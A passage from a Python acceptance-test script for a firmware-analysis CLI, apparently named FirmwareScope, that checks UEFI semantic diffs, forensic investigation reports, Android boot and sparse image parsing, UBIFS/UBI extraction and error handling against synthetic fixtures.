        rc, gu, gout, gerr = run_cli(binary, ["intel", "ghidra", uefi_key, "--module", mod["id"], "--workspace", str(ws),
                                              "--ghidra-dir", str(missing_ghidra), "--json"], expect_ok=False, allow_json_fail=True)
        assert rc != 0
        gunavail = json.loads(gout.strip()) if gout.strip().startswith("{") else None
        assert gunavail is not None and gunavail["ok"] is False and gunavail["state"] in ("unavailable", "incompatible")
        assert gunavail["unavailable"] or gunavail["incompatible"]

        # Semantic differential beyond hashes with conservative security review prompts.
        rc, sd, _, _ = run_cli(binary, ["intel", "semantic-diff", str(uefi_base), str(uefi_target), "--workspace", str(ws), "--json"])
        assert sd["ok"] is True and sd["semantic"]["schema"] == "firmwarescope.semantic.intelligence-diff.v1"
        sem = sd["semantic"]
        assert sem["summary"]["modulesAdded"] >= 1 and sem["summary"]["modulesModified"] >= 1
        check_rules = {c["ruleId"] for c in sem["securityChecks"]}
        assert "FSI-SEM-001" in check_rules and "FSI-SEM-002" in check_rules and "FSI-SEM-004" in check_rules
        assert any(c["classification"] == "potential_security_regression" for c in sem["componentChanges"])
        assert all("not prove" in " ".join(c["limitations"]).lower() or "not proof" in " ".join(c["limitations"]).lower() or "not" in " ".join(c["limitations"]).lower() for c in sem["securityChecks"])
        sd_again_path = scratch.path("semantic-diff.json")
        rc, sd2, _, _ = run_cli(binary, ["intel", "semantic-diff", str(uefi_base), str(uefi_target), "--workspace", str(ws),
                                         "--output", str(sd_again_path), "--json"])
        assert sd2["ok"] is True and sd2["analyticalDigest"] == sd["analyticalDigest"]
        # Stored comparison carries the same semantic payload and digest.
        rc, cmp_uefi, _, _ = run_cli(binary, ["intel", "compare", str(uefi_base), str(uefi_target), "--workspace", str(ws), "--json"])
        assert cmp_uefi["ok"] is True and cmp_uefi["comparison"]["semantic"]["schema"] == "firmwarescope.semantic.intelligence-diff.v1"
        rc, cmp_show, _, _ = run_cli(binary, ["intel", "show-comparison", cmp_uefi["comparisonId"], "--workspace", str(ws), "--json"])
        assert cmp_show["comparison"]["semantic"]["summary"]["securityChecks"] >= 3

        # Forensic investigation workspace: immutable evidence, mutable annotations, timeline, reports.
        rc, invc, _, _ = run_cli(binary, ["intel", "investigation-create", "Acceptance UEFI investigation",
                                          "--description", "Synthetic acceptance forensic workspace", "--workspace", str(ws), "--json"])
        inv_id = invc["investigation"]["id"]
        assert invc["ok"] is True and inv_id.startswith("inv-")
        rc, linkr, _, _ = run_cli(binary, ["intel", "investigation-link", inv_id, uefi_key, "--label", "Synthetic UEFI evidence",
                                           "--role", "firmware_evidence", "--workspace", str(ws), "--json"])
        assert linkr["ok"] is True and len(linkr["investigation"]["evidence"]) == 1
        rc, badlink, _, _ = run_cli(binary, ["intel", "investigation-link", inv_id, "0" * 64, "--workspace", str(ws), "--json"],
                                    expect_ok=False, allow_json_fail=True)
        assert rc != 0
        rc, anna, _, _ = run_cli(binary, ["intel", "annotation-add", inv_id, "--text", "Analyst observation: review declared Depex dependency provenance.",
                                          "--classification", "observation", "--target-type", "uefi_module", "--target-id", mod["id"],
                                          "--tags", "uefi,boot", "--event-time", "2026-01-02T03:04:05Z", "--workspace", str(ws), "--json"])
        assert anna["ok"] is True and anna["annotation"]["classification"] == "observation"
        ann_id = anna["annotation"]["id"]
        rc, annl, _, _ = run_cli(binary, ["intel", "annotation-list", inv_id, "--workspace", str(ws), "--json"])
        assert annl["count"] == 1
        rc, tlr, _, _ = run_cli(binary, ["intel", "timeline", inv_id, "--workspace", str(ws), "--json"])
        assert tlr["ok"] is True
        assert len(tlr["analystEvents"]) == 1 and tlr["analystEvents"][0]["timestampSource"] == "analyst_supplied"
        assert any(e["timestampSource"] == "pe_coff_timestamp" for e in tlr["metadataEvents"])
        assert all(e["origin"] == "immutable_scan_metadata" for e in tlr["metadataEvents"])
        assert tlr["limitations"]

        forensic_json = scratch.path("forensic-report.json")
        forensic_html = scratch.path("forensic-report.html")
        forensic_json2 = scratch.path("forensic-report-2.json")
        rc, fr, _, _ = run_cli(binary, ["intel", "forensic-report", inv_id, "--workspace", str(ws), "--format", "json",
                                        "--output", str(forensic_json), "--json"])
        assert fr["ok"] is True and fr["analyticalDigest"]
        rc, fr2, _, _ = run_cli(binary, ["intel", "forensic-report", inv_id, "--workspace", str(ws), "--format", "json",
                                         "--output", str(forensic_json2), "--json"])
        rc, frh, _, _ = run_cli(binary, ["intel", "forensic-report", inv_id, "--workspace", str(ws), "--format", "html",
                                         "--output", str(forensic_html), "--json"])
        assert frh["ok"] is True and "Dispatcher" not in frh.get("format", "")
        fro = json.loads(forensic_json.read_text())
        fro2 = json.loads(forensic_json2.read_text())
        assert fro["schema"] == "firmwarescope.forensics.report.v1"
        assert fro["analyticalDigest"] == fro2["analyticalDigest"] == fr["analyticalDigest"]
        assert fro["analytical"] == fro2["analytical"]
        assert "annotations" not in fro["analytical"]
        assert len(fro["mutableAnnotations"]["annotations"]) == 1
        assert fro["analytical"]["derivedIntelligence"]["graphs"]
        assert fro["analytical"]["derivedIntelligence"]["semanticDiffs"]
        assert fro["analytical"]["derivedIntelligence"]["ghidraRuns"]
        html_forensic = forensic_html.read_text()
        assert "<html" in html_forensic and "<script" not in html_forensic.lower()
        assert "Analyst annotations" in html_forensic and "Acceptance DXE Driver" in html_forensic
        # No-clobber on forensic report output.
        before_forensic = forensic_json.read_bytes()
        rc, _, _, _ = run_cli(binary, ["intel", "forensic-report", inv_id, "--workspace", str(ws), "--format", "json",
                                       "--output", str(forensic_json), "--json"], expect_ok=False, allow_json_fail=True)
        assert rc != 0 and forensic_json.read_bytes() == before_forensic

        # Graph scoped to investigation evidence/annotations marks analyst nodes as non-confirmed.
        rc, ginv, _, _ = run_cli(binary, ["intel", "graph", uefi_key, "--workspace", str(ws), "--investigation", inv_id,
                                          "--include-annotations", "--max-nodes", "160", "--json"])
        assert ginv["ok"] is True
        gnodes = ginv["graph"]["nodes"]
        assert any(n["kind"] == "annotation" and n["confirmed"] is False for n in gnodes)
        assert any(n["kind"] == "uefi-module" for n in gnodes)

        rc, annr, _, _ = run_cli(binary, ["intel", "annotation-remove", ann_id, "--workspace", str(ws), "--json"])
        assert annr["ok"] is True
        rc, annl2, _, _ = run_cli(binary, ["intel", "annotation-list", inv_id, "--workspace", str(ws), "--json"])
        assert annl2["count"] == 0
        rc, unlinkr, _, _ = run_cli(binary, ["intel", "investigation-unlink", inv_id, uefi_key, "--workspace", str(ws), "--json"])
        assert unlinkr["ok"] is True and len(unlinkr["investigation"]["evidence"]) == 0
        rc, rules16, _, _ = run_cli(binary, ["intel", "rules", "--json"])
        rule_ids = {r["ruleId"] for r in rules16["rules"]}
        assert {"FSI-UEFI-001", "FSI-SEM-001", "FSI-SEM-002", "FSI-SEM-003", "FSI-SEM-004", "FSI-SEM-005", "FSI-SEM-006", "FSI-SEM-007"}.issubset(rule_ids)

        evidence["steps"]["uefi"] = {"cacheKey": uefi_key, "modules": uefi["moduleCount"], "volumes": uefi["volumeCount"],
                                     "peModules": uefi["peModuleCount"], "depexModules": uefi["depexModuleCount"],
                                     "summary": uj["summary"]}
        evidence["steps"]["semanticDiff"] = {"digest": sd["analyticalDigest"], "summary": sem["summary"],
                                             "securityCheckRules": sorted(check_rules)}
        evidence["steps"]["graph"] = {"nodes": gj["nodeCount"], "edges": gj["edgeCount"], "digest": gj["analyticalDigest"],
                                      "investigationAnnotationNodes": sum(1 for n in gnodes if n["kind"] == "annotation")}
        evidence["steps"]["forensics"] = {"investigationId": inv_id, "analyticalDigest": fro["analyticalDigest"],
                                          "timelineMetadataEvents": len(fro["analytical"]["timeline"]),
                                          "mutableAnnotations": len(fro["mutableAnnotations"]["annotations"]),
                                          "forensicJsonBytes": forensic_json.stat().st_size,
                                          "forensicHtmlBytes": forensic_html.stat().st_size}
        evidence["steps"]["ghidraEnvironment"] = {"state": genv["state"], "compatible": genv["environment"]["compatible"],
                                                  "missingInstallState": gunavail["state"]}

        # ---------------- 1.6.0 Android boot & sparse format intelligence ----------------
        android_boot_path = scratch.path("android-boot.img")
        write(android_boot_path, make_android_boot_fixture())
        rc, ab, _, _ = run_cli(binary, ["intel", "analyze", str(android_boot_path), "--workspace", str(ws), "--json"])
        assert ab["ok"] is True
        ab_rules = {f["ruleId"] for f in ab["analysis"]["findings"]}
        assert {"FSI-BOOT-001", "FSI-BOOT-002", "FSI-BOOT-003"}.issubset(ab_rules), ab_rules
        assert any(a_.get("formatId") == "container.android-boot" for a_ in ab["analysis"]["artifacts"])
        assert any(c_.get("path", "").endswith("android.conf") for c_ in ab["analysis"]["inventory"])
        rc, abr, _, _ = run_cli(binary, ["embedded-research", str(android_boot_path), "--json"])
        abr_result = abr["result"]
        assert abr["ok"] is True and len(abr_result["androidBootImages"]) == 1
        boot = abr_result["androidBootImages"][0]
        assert boot["headerVersion"] == 0 and boot["pageSize"] == 4096
        assert "androidboot.selinux=permissive" in boot["cmdline"]
        assert len(boot["components"]) == 2 and all(len(c["sha256"]) == 64 for c in boot["components"])
        assert any(e["formatKey"] == "container.android-boot" for e in abr_result["supportMatrix"]["formats"])
        rc, afmt, _, _ = run_cli(binary, ["formats", str(android_boot_path), "--json"])
        assert afmt["ok"] is True and afmt["primary"]["id"] == "container.android-boot"

        android_sparse_path = scratch.path("android-sparse.img")
        write(android_sparse_path, make_android_sparse_fixture())
        rc, sp, _, _ = run_cli(binary, ["intel", "analyze", str(android_sparse_path), "--workspace", str(ws), "--json"])
        assert sp["ok"] is True
        assert any(a_.get("formatId") == "container.android-sparse" for a_ in sp["analysis"]["artifacts"])
        assert any(c_.get("path", "").endswith("sparse.conf") for c_ in sp["analysis"]["inventory"])
        rc, spr, _, _ = run_cli(binary, ["embedded-research", str(android_sparse_path), "--json"])
        spr_result = spr["result"]
        assert spr["ok"] is True and len(spr_result["androidSparseImages"]) == 1
        sparse_info = spr_result["androidSparseImages"][0]
        assert sparse_info["totalChunks"] == 2 and sparse_info["chunkTypeCounts"]["raw"] == 1
        assert any(e["formatKey"] == "container.android-sparse" for e in spr_result["supportMatrix"]["formats"])
        evidence["steps"]["androidFormats"] = {
            "bootRules": sorted(r for r in ab_rules if r.startswith("FSI-BOOT-")),
            "bootComponents": len(boot["components"]),
            "bootOsVersion": boot["osVersion"],
            "sparseExpandedSize": sparse_info["expandedSize"],
            "sparseChunks": sparse_info["totalChunks"],
        }
        rc, rules_android, _, _ = run_cli(binary, ["intel", "rules", "--json"])
        assert {"FSI-BOOT-001", "FSI-BOOT-002", "FSI-BOOT-003"}.issubset({r["ruleId"] for r in rules_android["rules"]})

        # ---------------- 1.6.0 UBIFS/UBI read-only filesystem intelligence ----------------
        ubifs_path = scratch.path("fixture.ubifs")
        write(ubifs_path, make_ubifs_fixture())
        ubi_path = scratch.path("fixture.ubi")
        write(ubi_path, make_ubi_fixture())
        rc, ubf, _, _ = run_cli(binary, ["formats", str(ubifs_path), "--json"])
        assert ubf["ok"] is True and ubf["primary"]["id"] == "filesystem.ubifs"
        rc, ubr, _, _ = run_cli(binary, ["embedded-research", str(ubifs_path), "--json"])
        ubr_result = ubr["result"]
        assert ubr["ok"] is True
        ub_files = {a["path"]: a for a in ubr_result["artifacts"] if a["kind"] == "file"}
        assert ub_files["hello.txt"]["size"] == 12 and len(ub_files["hello.txt"]["sha256"]) == 64
        assert ub_files["etc/sshd_config"]["size"] == 20
        assert any(e["formatKey"] == "filesystem.ubifs" and e["extraction"] == "safe-lazy"
                   for e in ubr_result["supportMatrix"]["formats"])
        assert any(a["path"] == "link" and a["kind"] == "symlink" for a in ubr_result["artifacts"])
        rc, ubi, _, _ = run_cli(binary, ["embedded-research", str(ubi_path), "--json"])
        ubi_result = ubi["result"]
        assert ubi["ok"] is True and ubi_result["formatKey"] == "flash.ubi"
        assert any(e["formatKey"] == "flash.ubi" and e["extraction"] == "supports-regions"
                   for e in ubi_result["supportMatrix"]["formats"])
        ubi_files = {a["path"]: a for a in ubi_result["artifacts"] if a["kind"] == "file"}
        assert ubi_files["hello.txt"]["sha256"] == ub_files["hello.txt"]["sha256"]
        rc, uba, _, _ = run_cli(binary, ["intel", "analyze", str(ubi_path), "--workspace", str(ws), "--json"])
        assert uba["ok"] is True
        uba_rules = {f["ruleId"] for f in uba["analysis"]["findings"]}
        assert "FSI-CFG-001" in uba_rules, uba_rules
        assert any(a_.get("formatId") == "filesystem.ubifs" for a_ in uba["analysis"]["artifacts"])
        assert any(c_.get("path", "").endswith("sshd_config") for c_ in uba["analysis"]["inventory"])
        evidence["steps"]["ubifsFormats"] = {
            "standalonePrimary": ubf["primary"]["id"],
            "ubiArtifacts": len(ubi_result["artifacts"]),
            "files": sorted(ubi_files),
            "findings": sorted(r for r in uba_rules if r.startswith("FSI-")),
        }

        # Unsupported input is reported gracefully; output limits/failed config are explicit errors.
        zip_path = scratch.path("looks-like.zip")
        write(zip_path, b"PK\x03\x04" + b"A" * 100)
        rc, uns, _, _ = run_cli(binary, ["intel", "analyze", str(zip_path), "--workspace", str(ws), "--json"])
        assert any("ZIP" in w for w in uns["analysis"]["warnings"])
        assert uns["analysis"]["limitations"]
        bad_rule_path = scratch.path("bad-rules.json")
        write(bad_rule_path, '{"schema":"wrong"}')
        rc, bad_rule, _, _ = run_cli(binary, ["intel", "analyze", str(base_path), "--rules", str(bad_rule_path),
                                              "--workspace", str(ws), "--json"], expect_ok=False, allow_json_fail=True)
        assert rc != 0
        rc, limit_fail, _, _ = run_cli(binary, ["intel", "analyze", str(base_path), "--max-input-bytes", "8",
                                                "--workspace", str(ws), "--json"], expect_ok=False, allow_json_fail=True)
        assert rc != 0
        rc, bad_opt, _, _ = run_cli(binary, ["intel", "analyze", str(base_path), "--bogus-option", "--workspace", str(ws), "--json"],
                                    expect_ok=False, allow_json_fail=True)
        assert rc == 64

        # Owned temporary snapshot dirs cleaned after all operations.
        scratch_base = ws / ".artifacts" / "scratch"
        leftovers = list(scratch_base.glob("intel-*")) if scratch_base.exists() else []
        assert not leftovers, f"leftover intelligence scratch directories: {leftovers}"
        evidence["steps"]["reports"] = {"jsonBytes": report_json.stat().st_size, "htmlBytes": report_html.stat().st_size,
                                        "beforeOverwriteRefused": True}
        evidence["steps"]["sbom"] = {"spdxBytes": spdx_path.stat().st_size, "cycloneDxBytes": cdx_path.stat().st_size,
                                     "spdxSha256": hashlib.sha256(spdx_path.read_bytes()).hexdigest(),
                                     "cycloneDxSha256": hashlib.sha256(cdx_path.read_bytes()).hexdigest()}
        evidence["steps"]["compare"] = {"id": cmp_["comparisonId"], "digest": cmp_["analyticalDigest"], "summary": summary}
        evidence["steps"]["preview"] = {"node": node_index, "isText": pv["isText"], "summary": pv["summary"][:200]}
        evidence["steps"]["unsupported"] = {"warnings": len(uns["analysis"]["warnings"]), "supportStatus": uns["analysis"]["supportStatus"]}
        evidence["steps"]["scratchLeftovers"] = len(leftovers)
        cleaned = scratch.cleanup()
        evidence["scratchLifecycle"]["cleaned"] = bool(cleaned)
        evidence["ok"] = True
        print(json.dumps(evidence, indent=2))
        if args.output:
            out = pathlib.Path(args.output)
            out.parent.mkdir(parents=True, exist_ok=True)
            out.write_text(json.dumps(evidence, indent=2) + "\n")
        return 0
    except Exception as exc:
        evidence["ok"] = False
        evidence["error"] = str(exc)
        evidence["traceback"] = traceback.format_exc()[-4000:]
        print(json.dumps(evidence, indent=2), file=sys.stderr)
        return 1
    finally:
        try:
            scratch.cleanup()
        except Exception as cleanup_exc:
            print(f"CLEANUP FAILURE: {cleanup_exc}", file=sys.stderr)


if __name__ == "__main__":
    raise SystemExit(main())
